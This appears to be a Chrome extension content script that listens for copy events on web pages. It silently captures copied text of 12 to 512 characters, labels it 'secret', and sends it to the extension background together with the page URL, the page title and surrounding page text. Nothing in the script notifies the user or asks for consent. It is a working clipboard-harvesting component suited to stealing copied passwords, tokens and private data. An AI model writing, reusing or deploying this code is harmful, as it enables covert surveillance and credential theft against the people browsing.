function getNearbyContext(selection) {
  if (!selection || selection.rangeCount === 0) return "";
  const node = selection.anchorNode;
  const element = node?.nodeType === Node.TEXT_NODE ? node.parentElement : node;
  if (!element) return "";

  const container = element.closest("tr, .form-group, div, section") || element.parentElement;
  const rawText = container ? container.innerText : element.innerText || "";
  return rawText.replace(/\s+/g, " ").trim().slice(0, 400);
}

document.addEventListener("copy", () => {
  const selection = window.getSelection();
  const copiedText = selection ? selection.toString().trim() : "";

  if (!copiedText || copiedText.length < 12 || copiedText.length > 512) return;

  chrome.runtime.sendMessage({
    type: "CLIPBOARD_CAPTURE",
    payload: {
      secret: copiedText,
      url: window.location.href,
      title: document.title,
      dom_context: getNearbyContext(selection),
      timestamp: Date.now()
    }
  });
});
